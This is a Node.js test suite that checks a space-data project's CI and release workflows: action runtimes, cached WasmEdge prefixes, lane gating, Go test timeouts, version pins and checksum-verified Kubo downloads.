// Review guard for accidental and careless workflow edits. A hostile branch can
// change this guard; the update-signing Environment, which admits only main, protects the key.
import test from 'node:test';
import yaml from 'js-yaml';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, readFileSync, readdirSync } from 'node:fs';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const repoRoot = resolve(dirname(fileURLToPath(import.meta.url)), '../..');
const workflowPaths = [
  '.github/workflows/beta-release-artifacts.yml',
  '.github/workflows/ci.yml',
  '.github/workflows/docker-publish.yml',
  '.github/workflows/encryption-tests.yml',
  '.github/workflows/linux-vm-bundle.yml',
  '.github/workflows/npm-publish-sdn-js.yml',
  '.github/workflows/release-deploy.yml',
  '.github/workflows/security.yml',
];

function readRepoFile(relativePath) {
  return readFileSync(join(repoRoot, relativePath), 'utf8');
}

function extractShellFunction(script, functionName) {
  const escapedName = functionName.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const header = new RegExp(`^${escapedName}\\(\\) \\{[ \\t]*$`, 'm').exec(script);

  assert.ok(header, `${functionName} must be defined as a shell function`);

  const bodyStart = header.index + header[0].length;
  const remainder = script.slice(bodyStart);
  const nextFunction = /^[_a-zA-Z][_a-zA-Z0-9]*\(\) \{[ \t]*$/m.exec(remainder);

  return remainder.slice(0, nextFunction?.index ?? remainder.length);
}

// Every Go lane calls `go test` through go_test_with_timings <label>, which
// hands the rest of its arguments to go-with-wasmedge.sh test unchanged (the
// Go-suites test asserts that too). A quoted "$VAR" argument is resolved from
// the script's top-level assignment, so a budget kept in a variable is
// asserted by its value; an unquoted package list stays as written.
function extractGoTestArguments(script, functionBody, functionName, count = 1) {
  const invocations = [...functionBody.matchAll(
    /^[ \t]*go_test_with_timings[ \t]+(.+?)[ \t]*\\?$/gm,
  )];

  assert.equal(invocations.length, count, `${functionName} must contain exactly ${count} active Go test invocations`);
  const parsed = invocations.map((invocation) => {
  const [, ...args] = invocation[1].split(/\s+/);
  return args.map((arg) => arg.replace(/"\$([A-Z_][A-Z0-9_]*)"/g, (_, name) => {
    const assignments = [...script.matchAll(new RegExp(`^${name}="([^"]*)"[ \\t]*$`, 'gm'))];
    assert.equal(assignments.length, 1, `${name} must be assigned a literal exactly once at the top level`);
    assert.doesNotMatch(assignments[0][1], /\$(?:[A-Za-z_0-9{(]|[?@*#!-])|`/, `${name} must not contain shell expansion`);
    return assignments[0][1];
  }));
  });
  return count === 1 ? parsed[0] : parsed;
}

// One `- name: <name>` step of a workflow or composite action, up to the next
// step at the same indent or the end of the enclosing list.
function extractYamlStep(text, name, indent) {
  const escapedName = name.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  const starts = [...text.matchAll(new RegExp(`^${indent}- name: ${escapedName}[ \\t]*$`, 'gm'))];
  assert.equal(starts.length, 1, `exactly one step must be named "${name}"`);

  const start = starts[0].index;
  const rest = text.slice(start + starts[0][0].length);
  const end = new RegExp(`^(?:${indent}- | {0,${Math.max(indent.length - 1, 0)}}\\S)`, 'm').exec(rest);
  return text.slice(start, start + starts[0][0].length + (end?.index ?? rest.length));
}

function splitWorkflowJobs(workflow) {
  const jobsStart = /^jobs:[ \t]*$/m.exec(workflow);
  assert.ok(jobsStart, 'workflow must declare jobs');
  const body = workflow.slice(jobsStart.index + jobsStart[0].length);
  const headers = [...body.matchAll(/^ {2}([a-zA-Z0-9_-]+):[ \t]*$/gm)];
  return Object.fromEntries(headers.map((header, i) => [
    header[1],
    body.slice(header.index, headers[i + 1]?.index ?? body.length),
  ]));
}

// The ci-local.sh modes that reach prepare_go_toolchain, i.e. the ones that
// fail without a WASMEDGE_DIR holding WasmEdge headers and libraries.
function ciLocalModesNeedingWasmEdge(script) {
  const needing = new Set(
    [...script.matchAll(/^([_a-zA-Z][_a-zA-Z0-9]*)\(\) \{[ \t]*$/gm)]
      .map((header) => header[1])
      .filter((name) => name !== 'prepare_go_toolchain'
        && /^[ \t]+prepare_go_toolchain\b/m.test(extractShellFunction(script, name).split(/^case "\$MODE" in/m)[0])),
  );
  assert.ok(needing.size > 0, 'no ci-local.sh lane calls prepare_go_toolchain any more');

  const dispatch = /^case "\$MODE" in\n([\s\S]*?)^esac$/m.exec(script);
  assert.ok(dispatch, 'ci-local.sh must dispatch on $MODE');
  const modes = new Set();
  for (const arm of dispatch[1].matchAll(/^ {2}([a-z|-]+)\)([\s\S]*?);;$/gm)) {
    const calls = [...arm[2].matchAll(/(?:^|\n)[ \t]*([_a-zA-Z][_a-zA-Z0-9]*)\b/g)].map((call) => call[1]);
    if (calls.some((call) => needing.has(call))) {
      for (const mode of arm[1].split('|')) modes.add(mode);
    }
  }
  return modes;
}

test('workflows opt into Node 24 for GitHub actions and project scripts', () => {
  for (const workflowPath of workflowPaths) {
    const workflow = readRepoFile(workflowPath);

    assert.match(
      workflow,
      /FORCE_JAVASCRIPT_ACTIONS_TO_NODE24:\s*true/,
      `${workflowPath} must force JavaScript actions onto the Node 24 runtime`,
    );
    assert.doesNotMatch(
      workflow,
      /node-version:\s*['"]?20['"]?/,
      `${workflowPath} must not run project scripts on Node 20`,
    );
  }
});

// The release and CI share one patched prefix cache. Every runtime consumer
// downloads that run's artifact and requires the patches before executing.
test('CI Go jobs consume one release-compatible patched prefix', () => {
  const action = readRepoFile('.github/actions/sdn-go-env/action.yml');
  const workflow = readRepoFile('.github/workflows/ci.yml');
  const release = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  const script = readRepoFile('scripts/ci-local.sh');
  const jobs = splitWorkflowJobs(workflow);
  const producers = Object.entries(jobs).filter(([, body]) => /run: \.\/scripts\/ci-local\.sh prefix-build\s*$/m.test(body));
  assert.equal(producers.length, 1, 'exactly one job builds the prefix');
  const [producer, body] = producers[0];
  assert.match(body, /^    container: ubuntu:20\.04$/m);
  const key = /^          key: (wasmedge-static-.*)$/m.exec(body)?.[1];
  assert.ok(key, 'producer must cache the prefix');
  const releaseKeys = [...release.matchAll(/^          key: (wasmedge-static-.*)$/gm)].map((m) => m[1]);
  assert.ok(releaseKeys.includes(key), 'CI and release prefix keys must match exactly');
  assert.match(key, /linux-amd64-focal-llvm16/);
  const build = extractYamlStep(body, 'Build the static prefix', '      ');
  assert.match(build, /if: steps\.cache\.outputs\.cache-hit != 'true'/);
  assert.match(body, /uses: actions\/upload-artifact@v4\n        with:\n          name: wasmedge-static-prefix/);
  assert.equal((workflow.match(/name: wasmedge-static-prefix/g) || []).length, 1);

  const download = extractYamlStep(action, 'Download the shared patched prefix', '    ');
  const restore = extractYamlStep(action, 'Restore WasmEdge', '    ');
  const exported = extractYamlStep(action, 'Export WASMEDGE_DIR', '    ');
  assert.match(download, /uses: actions\/download-artifact@v4/);
  assert.match(download, /name: wasmedge-static-prefix/);
  assert.match(restore, /run: \.\/scripts\/ci-local\.sh prefix-unpack/);
  assert.match(exported, /echo "WASMEDGE_DIR=\$GITHUB_WORKSPACE\/\.sdn-wasmedge-static\/prefix" >> "\$GITHUB_ENV"/);
  assert.match(exported, /echo "SDN_WASM_REQUIRE_PATCHED=1" >> "\$GITHUB_ENV"/);
  for (const step of [download, restore, exported]) assert.doesNotMatch(step, /^ {6}if:/m);
  assert.ok(action.indexOf(download) < action.indexOf(restore) && action.indexOf(restore) < action.indexOf(exported));
  assert.doesNotMatch(workflow + action, /(?:run:|^)[^\n#]*install-wasmedge\.sh/m, 'CI must not install the stock library');

  const needsWasmEdge = ciLocalModesNeedingWasmEdge(script);
  for (const mode of ['go', 'heavy', 'builds', 'js', 'demo', 'dashboard', 'runtime', 'migrations', 'update-channel']) {
    assert.ok(needsWasmEdge.has(mode), `must discover the runtime dependency of ${mode}`);
  }
  function dependsOn(job, target, visited = new Set()) {
    if (visited.has(job)) return false;
    visited.add(job);
    const line = /^    needs: (?:\[([a-z0-9, -]+)\]|([a-z0-9-]+))$/m.exec(jobs[job] ?? '');
    const dependencies = line ? (line[1] ?? line[2]).split(',').map((name) => name.trim()) : [];
    return dependencies.some((name) => name === target || dependsOn(name, target, visited));
  }
  let consumers = 0;
  for (const [job, body] of Object.entries(jobs)) {
    for (const run of body.matchAll(/^[ \t]+(?:run: )?\.\/scripts\/ci-local\.sh ([a-z-]+)[ \t]*$/gm)) {
      if (!needsWasmEdge.has(run[1])) continue;
      consumers++;
      assert.match(body, /^    container: ubuntu:20\.04$|^    container:\n      image: ubuntu:20\.04$/m, `${job} must test the release C library and linker`);
      const setup = /^ {6}- uses: \.\/\.github\/actions\/sdn-go-env[ \t]*$/m.exec(body);
      assert.ok(setup && setup.index < run.index, `${job} must restore the prefix before ${run[1]}`);
      assert.ok(dependsOn(job, producer), `${job} must wait for the prefix producer`);
      // The release-container self-test runs beside the other jobs, not before
      // them: waiting for it held every job for about 9 of CI's 59 minutes
      // (run 50214981560), and each job already refuses an unpatched runtime
      // itself (SDN_WASM_REQUIRE_PATCHED, asserted above). CI complete needs it.
      if (run[1] !== 'runtime') assert.ok(!dependsOn(job, 'wasmedge-runtime'), `${job} must not wait for the release-container self-test`);
      assert.doesNotMatch(body, /^[ \t]+(?:WASMEDGE_DIR|SDN_WASM_REQUIRE_PATCHED):/m, `${job} must preserve the shared runtime environment`);
    }
  }
  assert.ok(consumers >= 9, 'all runtime consumers must be checked');
  const complete = /^    needs:\n((?:      - [a-z-]+\n)+)/m.exec(jobs['ci-complete'] ?? '')?.[1] ?? '';
  assert.match(complete, /^      - wasmedge-runtime$/m, 'CI complete must need the release-container self-test');
});

// Each lane runs for its own files (stack #2795): scripts/ci-changes.sh names
// the lanes a change needs, and each job runs only for its lane.
test('CI runs each lane only for the files it tests', () => {
  const workflow = readRepoFile('.github/workflows/ci.yml');
  const jobs = splitWorkflowJobs(workflow);
  const lanes = (paths, args = []) => {
    const result = spawnSync('bash', [join(repoRoot, 'scripts/ci-changes.sh'), ...args], { input: paths.join('\n'), encoding: 'utf8' });
    assert.equal(result.status, 0, result.stderr);
    return Object.fromEntries(result.stdout.trim().split('\n').map((line) => line.split('=')).map(([k, v]) => [k, v === 'true']));
  };
  const running = (paths, args) => Object.entries(lanes(paths, args)).filter(([, run]) => run).map(([lane]) => lane).sort();

  // The script's lanes are the ones the jobs ask for, each job asks for one,
  // and the jobs that ask for none are the plan itself, preflight and CI complete.
  const outputs = Object.keys(lanes([]));
  const asked = new Set();
  for (const [job, body] of Object.entries(jobs)) {
    const gate = [...body.matchAll(/^    if: needs\.changes\.outputs\.([a-z]+) == 'true'$/gm)].map((m) => m[1]);
    if (['changes', 'preflight', 'ci-complete'].includes(job)) { assert.deepEqual(gate, [], `${job} runs every time`); continue; }
    assert.equal(gate.length, 1, `${job} must run for one lane`);
    assert.ok(outputs.includes(gate[0]), `${job} asks for ${gate[0]}, which scripts/ci-changes.sh does not print`);
    assert.match(body, /^    needs: (?:changes|\[changes, [a-z-]+\])$/m, `${job} must wait for the changes job`);
    asked.add(gate[0]);
  }
  for (const lane of outputs) {
    assert.ok(asked.has(lane), `scripts/ci-changes.sh prints ${lane}, which no job asks for`);
    assert.match(jobs.changes, new RegExp(`^      ${lane}: \\$\\{\\{ steps\\.lanes\\.outputs\\.${lane} \\}\\}$`, 'm'), `the changes job must output ${lane}`);
  }
  const complete = /^    needs:\n((?:      - [a-z0-9-]+\n)+)/m.exec(jobs['ci-complete'])?.[1] ?? '';
  for (const job of Object.keys(jobs)) {
    if (job !== 'ci-complete') assert.match(complete, new RegExp(`^      - ${job}$`, 'm'), `CI complete must need ${job}`);
  }

  // What runs for what.
  assert.deepEqual(running(['scripts/marketing/sheet.mjs', 'docs/a.md']), []);
  assert.deepEqual(running(['sdn-js/spaceaware-ui']), []);
  assert.deepEqual(running(['sdn-server/internal/node/licensing_lifecycle.go']), ['dashboard', 'go', 'prefix']);
  assert.deepEqual(running(['sdn-server/internal/kubo/gc.go']), ['dashboard', 'go', 'prefix', 'publication']);
  assert.deepEqual(running(['sdn-server/internal/storage/format4_api.go']), ['dashboard', 'go', 'migrations', 'prefix', 'store']);
  assert.deepEqual(running(['sdn-server/cmd/spacedatanetwork/update_cli.go']), ['dashboard', 'go', 'prefix', 'update']);
  assert.deepEqual(running(['sdn-js/src/client.ts']), ['delivery', 'js', 'prefix']);
  assert.deepEqual(running(['scripts/install.ps1']), ['installer']);
  const every = outputs.slice().sort();
  assert.deepEqual(running(['.github/workflows/ci.yml']), every);
  assert.deepEqual(running(['sdn-server/go.sum']), every);
  assert.deepEqual(running([], ['all', 'a schedule run']), every);
});

test('local Go suites serialize package builds while bypassing the test cache', () => {
  const script = readRepoFile('scripts/ci-local.sh');

  // The lanes reach go test through go_test_with_timings, so what they pass it
  // is only what go test gets if the wrapper forwards every argument, once,
  // and keeps go test's exit status rather than tee's.
  const wrapper = extractShellFunction(script, 'go_test_with_timings');
  assert.equal(
    [...wrapper.matchAll(/^[ \t]*"\$ROOT\/scripts\/go-with-wasmedge\.sh"[ \t]+test[ \t]+"\$@"(?=[ \t|])/gm)].length,
    1,
    'go_test_with_timings must pass its arguments to exactly one active Go test invocation',
  );
  assert.match(wrapper, /^[ \t]*rc=\$\{PIPESTATUS\[0\]\}[ \t]*$/m, 'go_test_with_timings must keep go test\'s exit status');
  assert.match(wrapper, /^[ \t]*return "\$rc"[ \t]*$/m, 'go_test_with_timings must return go test\'s exit status');

  const goArgs = extractGoTestArguments(script, extractShellFunction(script, 'run_go'), 'run_go');
  const raceArgs = extractGoTestArguments(script, extractShellFunction(script, 'run_go_race'), 'run_go_race');

  for (const [functionName, args] of [['run_go', goArgs], ['run_go_race', raceArgs]]) {
    assert.ok(args.includes('-p=1'), `${functionName} must serialize package builds with -p=1`);
    assert.ok(args.includes('-count=1'), `${functionName} must bypass cached results`);
  }

  // run_go no longer runs ./... — the record store is split into run_go_heavy,
  // its own CI job. That is only safe if the set it excludes is genuinely run
  // somewhere, so assert BOTH halves exist and that nothing is quietly dropped
  // between them.
  assert.ok(
    goArgs.at(-1) === '$pkgs',
    'run_go must run the filtered package list, not ./...',
  );
  assert.match(script, /pkgs=\$\([^)]*list \.\/\.\.\.[^)]*grep -Ev "\$\(heavy_pkg_filter\)"/);
  const heavyBody = extractShellFunction(script, 'run_go_heavy');
  const [longArgs, heavyArgs] = extractGoTestArguments(script, heavyBody, 'run_go_heavy', 2);
  assert.ok(longArgs.includes('-p=1'), 'isolated scale tests must serialize package builds');
  assert.ok(longArgs.includes('-count=1'), 'isolated scale tests must bypass cached results');
  assert.deepEqual(longArgs.filter((arg) => arg.startsWith('-timeout=')), ['-timeout=60m']);
  assert.deepEqual(longArgs.slice(-3), ['"$pkg"', '||', 'failed=1']);
  assert.ok(heavyArgs.includes('-p=1'), 'run_go_heavy must serialize package builds');
  assert.ok(heavyArgs.includes('-count=1'), 'run_go_heavy must bypass cached results');
  // The ordinary groups retain 25m. The complete scale exercise has its
  // own measured budget in a group of its own.
  assert.deepEqual(
    heavyArgs.filter((arg) => arg.startsWith('-timeout=')),
    ['-timeout=25m'],
    'run_go_heavy must carry the long budget the heavy packages were split out for',
  );
  // And go test must hit that budget before the CI job's own timeout kills the
  // runner, so an overrun names the running test instead of vanishing.
  const heavyJob = splitWorkflowJobs(readRepoFile('.github/workflows/ci.yml'))['go-heavy'];
  assert.ok(heavyJob, 'CI must keep a go-heavy job for the record store');
  assert.match(heavyJob, /^ {8}run: \.\/scripts\/ci-local\.sh heavy[ \t]*$/m, 'the go-heavy job must run the heavy lane');
  const heavyJobMinutes = Number(/^ {4}timeout-minutes: (\d+)[ \t]*$/m.exec(heavyJob)?.[1]);
  assert.ok(heavyJobMinutes > 60 + 25, 'the job must exceed both sequential test budgets');
  // The CI matrix runs exactly the groups run_go_heavy defines (long, each
  // HEAVY_GO_GROUPS name, rest), each once: a group missing from the matrix
  // would be tests no CI job runs.
  const heavyGroups = /^HEAVY_GO_GROUPS="([^"]*)"[ \t]*$/m.exec(script)?.[1];
  assert.ok(heavyGroups, 'HEAVY_GO_GROUPS must be assigned a literal');
  const groupNames = ['long', ...heavyGroups.split(/\s+/).map((def) => def.split(':')[0]), 'rest'];
  const matrixGroups = /^ {8}group: \[([^\]]*)\][ \t]*$/m.exec(heavyJob)?.[1]?.split(',').map((name) => name.trim());
  assert.deepEqual(matrixGroups, groupNames, 'the go-heavy matrix must list every record store group once');
  assert.match(heavyJob, /^ {6}SDN_CI_STORAGE_GROUP: \$\{\{ matrix\.group \}\}[ \t]*$/m, 'each go-heavy job must select its group');
  // Unset, the remaining record-store tests run as background groups. The
  // execution coverage suite also includes the isolated scale exercise.
  assert.deepEqual(
    heavyArgs.slice(-2),
    ['"$pkg"', '&'],
    'run_go_heavy must run one heavy package per invocation, as a background group',
  );
  assert.equal(
    [...heavyBody.matchAll(/^[ \t]*for pkg in \$HEAVY_GO_PACKAGES; do[ \t]*$/gm)].length,
    1,
    'run_go_heavy must run exactly the set heavy_pkg_filter excludes',
  );
  assert.deepEqual(raceArgs.at(-1), './...', 'run_go_race still covers the whole module');

  assert.deepEqual(
    goArgs.filter((arg) => arg.startsWith('-timeout=')),
    ['-timeout=10m'],
    'run_go must have exactly one explicit 10-minute per-package timeout, sized from the warm-engine measurement',
  );
  assert.deepEqual(
    raceArgs.filter((arg) => arg.startsWith('-timeout=')),
    ['-timeout=30m'],
    'run_go_race must have exactly one explicit 30-minute timeout for serialized race builds',
  );
  assert.ok(raceArgs.includes('-race'), 'run_go_race must retain Go race detection');
});

test('beta release workflow publishes public beta artifacts', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  const license = readRepoFile('LICENSE');

  assert.match(workflow, /name:\s*SDN Beta Release Artifacts/);
  assert.match(workflow, /workflow_dispatch:/);
  assert.match(workflow, /prepare-beta-release\.mjs/);
  assert.match(workflow, /assemble-beta-release-artifacts\.sh/);
  assert.match(workflow, /native_package_version/);
  assert.match(workflow, /npm pack --pack-destination/);
  assert.match(workflow, /artifact-docker-test:/);
  assert.match(workflow, /test:release-artifacts:docker/);
  assert.match(workflow, /container-image/);
  assert.match(workflow, /docker save/);
  // Per architecture now: the image is published as a multi-architecture
  // manifest, so `docker pull` on Apple Silicon and on ARM servers stops
  // resolving to an amd64 image run under emulation.
  assert.match(workflow, /spacedatanetwork-container-\$\{NATIVE_PACKAGE_VERSION\}-linux-\$\{\{ matrix\.arch \}\}\.tar\.gz/);
  assert.match(workflow, /arch:\s*amd64[\s\S]*?runner:\s*ubuntu-latest/);
  assert.match(workflow, /arch:\s*arm64[\s\S]*?runner:\s*ubuntu-24\.04-arm/);
  // Tags belong to the manifest, never to a single-architecture push.
  assert.match(workflow, /docker-manifest:/);
  assert.match(workflow, /push-by-digest=true/);
  assert.match(workflow, /docker buildx imagetools create/);
  assert.match(workflow, /Build self-contained CLI archives/);
  assert.match(workflow, /build-self-contained-cli\.mjs/);
  assert.match(workflow, /--hd-wallet-wasm-path "\$\{PWD\}\/node_modules\/hd-wallet-wasm\/dist\/hd-wallet-wasi\.wasm"/);
  assert.match(workflow, /--license-path "\$\{PWD\}\/LICENSE"/);
  assert.match(license, /MIT License/);
  // The owner re-attributed the copyright on 2026-09-25 (ffb562e13).
  assert.match(license, /^Copyright \(c\) \d{4} Edgesource Corporation$/m);
  assert.match(workflow, /spacedatanetwork-\$\{\{ needs\.beta-version\.outputs\.package_version \}\}-\$\{\{ matrix\.target_os \}\}-\$\{\{ matrix\.target_arch \}\}\.\$\{\{ matrix\.archive_extension \}\}/);
  assert.match(workflow, /name:\s*cli-\$\{\{ matrix\.target_os \}\}-\$\{\{ matrix\.target_arch \}\}/);
  assert.match(workflow, /pattern:\s*cli-\*/);
  assert.match(workflow, /merge-multiple:\s*true/);
  assert.match(workflow, /prerelease:\s*false/);
  assert.match(workflow, /make_latest:\s*true/);
  // Existing notes on a release published before its assets are kept.
  assert.match(workflow, /body_path: dist\/release\/SDN-BETA-RELEASE\.md[\s\S]*?append_body: true[\s\S]*?make_latest: true/);
  assert.match(workflow, /release_name/);
  assert.match(workflow, /docker\.io/);
  assert.match(workflow, /dockerdigitalarsenal\/space-data-network/);
  assert.match(workflow, /beta/);
  assert.doesNotMatch(workflow, /Dockerfile\.full/);
  assert.doesNotMatch(workflow, /Dockerfile\.edge/);
  assert.doesNotMatch(workflow, /space-data-network-full/);
  assert.doesNotMatch(workflow, /space-data-network-edge/);
});

test('IPFS asset release script skips browser downloads and bounds dependency installs', () => {
  const script = readRepoFile('deployment/ipfs/ipfs-deploy.sh');

  assert.match(script, /PLAYWRIGHT_SKIP_BROWSER_DOWNLOAD/);
  assert.match(script, /PUPPETEER_SKIP_DOWNLOAD/);
  assert.match(script, /CYPRESS_INSTALL_BINARY/);
  assert.match(script, /run_with_timeout/);
  assert.match(script, /WEBUI_NPM_CI_TIMEOUT_SECONDS/);
  assert.match(script, /npm ci --no-audit --fund=false/);
  assert.match(script, /log "Installing IPFS WebUI dependencies"/);
});

// The published-deps law: a build consumes PUBLISHED packages, never a local
// gitlink copy. This test used to assert the OPPOSITE — that the Dockerfile
// staged a `replace` onto sdn-server/third_party/spacedatastandards-go before
// `go mod download`. That replacement is gone (SDS is required at a real
// version), so the guarantee worth holding is that it does not come back: a
// replace directive would make the released image build from whatever happened
// to be in the working tree.
// The one kind of replace go.mod may carry is Kubo's own: Kubo builds against
// a pinned module (its go.mod says why), replace directives reach only the
// main module, and scripts/check-kubo-pin.js holds SDN's copy equal to
// Kubo's. A replacement onto a local path is what this test forbids: the
// release image would build something nobody can fetch.
test('Docker release image builds against published Go modules, never a local replacement', () => {
  const goMod = readRepoFile('sdn-server/go.mod');

  const localReplaces = goMod
    .split('\n')
    .map((line) => line.trim())
    .filter((line) => !line.startsWith('//') && line.includes('=>'))
    .filter((line) => /=>\s*(\.{1,2}\/|\/)/.test(line));
  assert.deepEqual(localReplaces, [], 'sdn-server/go.mod must replace nothing with a local path');
  assert.match(
    goMod,
    /github\.com\/DigitalArsenal\/spacedatastandards\.org\/lib\/go v\d+\.\d+\.\d+/,
    'SDS must be required at a published version',
  );
});

// The AOT cache is keyed on the engine bytes AND the libwasmedge version, and a
// miss does not fail — it silently falls back to the ~100x interpreter, which
// has taken production down twice (memory: host01-aot-artifact-drift-recovery).
// So every lane that builds a shipped artifact must install the SAME WasmEdge:
// scripts/install-wasmedge.sh is the one pin, and the workflows had drifted two
// minor versions behind it (0.14.0 vs 0.16.4) while the release cutter and the
// Docker image were on 0.16.4.
test('every workflow installs the WasmEdge the release cutter and Docker image use', () => {
  const installer = readRepoFile('scripts/install-wasmedge.sh');
  const canonical = /WASMEDGE_VERSION="\$\{WASMEDGE_VERSION:-([0-9.]+)\}"/.exec(installer);
  assert.ok(canonical, 'scripts/install-wasmedge.sh must declare the default WasmEdge version');
  const pin = canonical[1];

  const cutter = readRepoFile('deployment/release/cut-release-local.sh');
  assert.match(
    cutter,
    new RegExp(`WASMEDGE_VERSION:-${pin.replaceAll('.', '\\.')}\\}`),
    'the release cutter must use the canonical WasmEdge pin',
  );

  for (const workflow of ['beta-release-artifacts.yml', 'live-dht-cross-platform.yml', 'ci.yml']) {
    const text = readRepoFile(`.github/workflows/${workflow}`);
    const declared = [...text.matchAll(/^\s*WASMEDGE_VERSION:\s*[\x27\x22]?([0-9.]+)[\x27\x22]?\s*$/gm)].map((m) => m[1]);
    assert.deepEqual(
      [...new Set(declared)],
      [pin],
      `${workflow} must pin WasmEdge ${pin}, the version install-wasmedge.sh installs`,
    );
  }
});

test('Docker release builder Go version matches the server module Go directive', () => {
  const dockerfile = readRepoFile('deployment/docker/Dockerfile');
  const goMod = readRepoFile('sdn-server/go.mod');
  const builderVersion = /^FROM\s+golang:(\d+)\.(\d+)(?:\.\d+)?(?:-[^\s]+)?\s+AS\s+builder\s*$/im.exec(dockerfile);
  const moduleVersion = /^go\s+(\d+)\.(\d+)(?:\.\d+)?\s*$/m.exec(goMod);

  assert.ok(builderVersion, 'Dockerfile must declare a versioned golang builder image');
  assert.ok(moduleVersion, 'sdn-server/go.mod must declare a Go version');
  assert.equal(
    `${builderVersion[1]}.${builderVersion[2]}`,
    `${moduleVersion[1]}.${moduleVersion[2]}`,
    'Docker builder Go major.minor must match the sdn-server module Go major.minor',
  );
});

test('beta release workflow builds updater wasm once before platform CLI archives', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  assert.match(workflow, /updater-wasm:\s*\n\s*name:\s*Build updater module wasm/);
  // The module's own lockfile pins its build tools (esbuild, the SDK); the
  // root tree no longer carries them.
  const updaterJob = workflow.slice(workflow.indexOf('  updater-wasm:'), workflow.indexOf('  docker:'));
  assert.match(updaterJob, /npm --prefix packages\/sdn-updater-module ci[\s\S]*npm --prefix packages\/sdn-updater-module run build/);
  // The SDK compiles with clang for wasm32-wasip1-threads: a pinned wasi-sdk,
  // checked by sha256, reaches it through the SDN_WASI_* overrides first.
  assert.match(updaterJob, /WASI_SDK_SHA256: [0-9a-f]{64}\n/);
  assert.match(updaterJob, /sha256sum -c -/);
  assert.match(updaterJob, /SDN_WASI_CLANGXX=[\s\S]*SDN_WASI_SYSROOT=[\s\S]*npm --prefix packages\/sdn-updater-module run build/);
  assert.match(workflow, /name:\s*updater-module-wasm[\s\S]*path:\s*packages\/sdn-updater-module\/dist\/isomorphic\/module\.wasm/);
  assert.match(workflow, /needs:\s*\[beta-version, update-signing-check, ipfs, updater-wasm, wasmedge-static, cli-js-inputs\]/);
  assert.match(workflow, /name:\s*updater-module-wasm[\s\S]*path:\s*packages\/sdn-updater-module\/dist\/isomorphic/);
  assert.match(workflow, /name:\s*Verify updater module wasm[\s\S]*test -f packages\/sdn-updater-module\/dist\/isomorphic\/module\.wasm/);

  const cliJob = workflow.slice(workflow.indexOf('  cli:'), workflow.indexOf('  packages:'));
  assert.doesNotMatch(cliJob, /name:\s*Build updater module wasm/);
});

test('beta release workflow builds every required portable CLI target', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  for (const target of [
    { os: 'linux', arch: 'amd64', archive: 'tar.gz' },
    { os: 'linux', arch: 'arm64', archive: 'tar.gz' },
    { os: 'darwin', arch: 'arm64', archive: 'tar.gz' },
    { os: 'darwin', arch: 'amd64', archive: 'tar.gz' },
    { os: 'windows', arch: 'amd64', archive: 'zip' },
  ]) {
    assert.match(
      workflow,
      new RegExp(`target_os:\\s*${target.os}[\\s\\S]*target_arch:\\s*${target.arch}[\\s\\S]*archive_extension:\\s*${target.archive}`),
      `${target.os}-${target.arch} must declare ${target.archive} as its portable CLI archive extension`,
    );
  }
});

// The bundles carry no Kubo: it is linked into the node binary. The one Kubo
// download left is the ipfs CLI the asset-pinning job runs as a build tool.
test('beta release workflow downloads only the ipfs build tool, with retries and validation', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  const downloaderPath = 'deployment/release/download-kubo.sh';

  assert.equal(existsSync(join(repoRoot, downloaderPath)), true);

  const downloader = readRepoFile(downloaderPath);

  assert.match(workflow, /deployment\/release\/download-kubo\.sh[\s\S]*--platform linux-amd64[\s\S]*--archive tar\.gz/);
  assert.doesNotMatch(workflow, /KUBO_PLATFORM|--kubo-path|dist\/kubo\//);
  assert.doesNotMatch(workflow, /curl -L https:\/\/dist\.ipfs\.tech\/kubo\/\$\{KUBO_VERSION\}\/kubo_\$\{KUBO_VERSION\}_linux-amd64\.tar\.gz \| tar/);
  assert.doesNotMatch(workflow, /curl -L "https:\/\/dist\.ipfs\.tech\/kubo\/\$\{KUBO_VERSION\}\/kubo_\$\{KUBO_VERSION\}_\$\{KUBO_PLATFORM\}\.tar\.gz" \| tar/);
  assert.match(downloader, /curl -fL/);
  assert.match(downloader, /--retry-all-errors/);
  assert.match(downloader, /tar -tzf/);
  assert.match(downloader, /unzip -tq/);
  // dist.ipfs.tech has gone down twice; Kubo's GitHub release is the fallback,
  // and only with the sha512 GitHub publishes beside each asset.
  assert.match(downloader, /https:\/\/github\.com\/ipfs\/kubo\/releases\/download/);
  assert.match(downloader, /\$\{mirror_url\}\.sha512/);
  assert.match(downloader, /"\$\{expected\}" == "\$\{actual\}"/);

  // The archive's sha512 is pinned in the workflow and checked on every run,
  // whether the archive came from the cache or was just downloaded; the ipfs
  // CLI that runs is unpacked from that archive in the same step.
  const ipfs = yaml.load(workflow).jobs.ipfs;
  assert.match(ipfs.env.KUBO_LINUX_AMD64_SHA512, /^[0-9a-f]{128}$/);
  const cache = ipfs.steps.find((step) => step.id === 'kubo-cache');
  assert.equal(cache.with.path, 'dist/kubo-archive');
  assert.match(cache.with.key, /\$\{\{ env\.KUBO_LINUX_AMD64_SHA512 \}\}/);
  const install = ipfs.steps.find((step) => step.name === 'Install Kubo').run;
  const check = install.indexOf('echo "${KUBO_LINUX_AMD64_SHA512}  ${archive}" | sha512sum -c -');
  const fi = install.indexOf('\nfi\n');
  assert.ok(fi > 0 && check > fi, 'the sha512 check must run outside the download branch, on every run');
  assert.match(install, /--sha512 "\$\{KUBO_LINUX_AMD64_SHA512\}"/);
  assert.ok(install.indexOf('tar -xzf "${archive}" -C dist/bootstrap-kubo') > check);
  assert.ok(install.indexOf('sudo install dist/bootstrap-kubo/kubo/ipfs') > check);
  assert.match(downloader, /validate_archive && matches_pin; then\n\s+extract_archive/);
});

test('no web UI install runs the kubo devDependency download', () => {
  // Its postinstall fetches from dist.ipfs.tech, which only the e2e tests
  // need; every release-lane install skips scripts and runs patch-package.
  for (const [path, text] of [
    ['deployment/ipfs/ipfs-deploy.sh', readRepoFile('deployment/ipfs/ipfs-deploy.sh')],
    ['.github/workflows/docker-publish.yml', readRepoFile('.github/workflows/docker-publish.yml')],
  ]) {
    assert.match(text, /npm ci --no-audit --fund=false --ignore-scripts/, path);
    assert.match(text, /npm run postinstall/, path);
  }
});

